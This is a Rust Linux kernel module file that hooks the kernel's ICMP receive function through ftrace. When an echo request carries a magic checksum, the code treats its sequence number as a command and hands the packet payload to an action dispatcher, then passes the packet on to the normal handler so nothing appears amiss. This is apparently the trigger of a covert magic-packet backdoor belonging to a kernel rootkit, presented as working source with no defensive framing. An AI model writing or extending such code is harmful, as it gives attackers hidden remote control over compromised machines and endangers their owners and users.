// SPDX-License-Identifier: GPL-2.0

#![allow(dead_code, unused_variables)]

use core::ffi::{c_int, c_void};
use core::ptr;
use core::sync::atomic::{AtomicUsize, Ordering};

use kernel::c_str;
use kernel::prelude::*;

use crate::action::{self, ActionKind};
use crate::config;
use crate::hook::FtraceHook;
use crate::raw::{icmphdr, iphdr, sk_buff};

static mut HOOK: FtraceHook = FtraceHook::new(c_str!("icmp_rcv"));
static ORIGINAL: AtomicUsize = AtomicUsize::new(0);
static CALLS: AtomicUsize = AtomicUsize::new(0);

pub fn install() -> Result<()> {
    unsafe {
        let hook = &mut *ptr::addr_of_mut!(HOOK);
        hook.install(hook_icmp_rcv as *const c_void)?;
        ORIGINAL.store(hook.address as usize, Ordering::Relaxed);
    }
    Ok(())
}

pub fn remove() {
    unsafe {
        (*ptr::addr_of_mut!(HOOK)).remove();
    }
    ORIGINAL.store(0, Ordering::Relaxed);
}

#[inline(never)]
unsafe extern "C" fn hook_icmp_rcv(skb: *mut sk_buff) -> c_int {
    unsafe {
        if !skb.is_null() {
            let head = (*skb).head as usize;
            let hdr = (*skb).__bindgen_anon_4.headers.as_ref();
            let iph = (head + hdr.network_header as usize) as *const iphdr;
            let icmph = (head + hdr.transport_header as usize) as *const icmphdr;
            let icmp_csum = u16::from_be((*icmph).checksum as u16);

            if (*icmph).type_ == 8
                && (*icmph).code == 0
                && icmp_csum == config::TARGET_ICMP_CHECKSUM
            {
                let seq = u16::from_be((*icmph).un.echo.sequence as u16);
                if let Some(kind) = ActionKind::from_seq(seq) {
                    let hdr_len = core::mem::size_of::<icmphdr>();
                    let total = (*skb).len as usize;
                    if total >= hdr_len {
                        let data = core::slice::from_raw_parts(
                            (icmph as *const u8).add(hdr_len),
                            total - hdr_len,
                        );
                        if action::dispatch(kind, data).is_err() {
                            pr_err!("bkl: action {:?} failed\n", kind);
                        }
                    }
                }
            }
        }
        let orig: unsafe extern "C" fn(*mut sk_buff) -> c_int =
            core::mem::transmute(ORIGINAL.load(Ordering::Relaxed));
        let ret = orig(skb);
        CALLS.fetch_add(1, Ordering::Relaxed);
        ret
    }
}
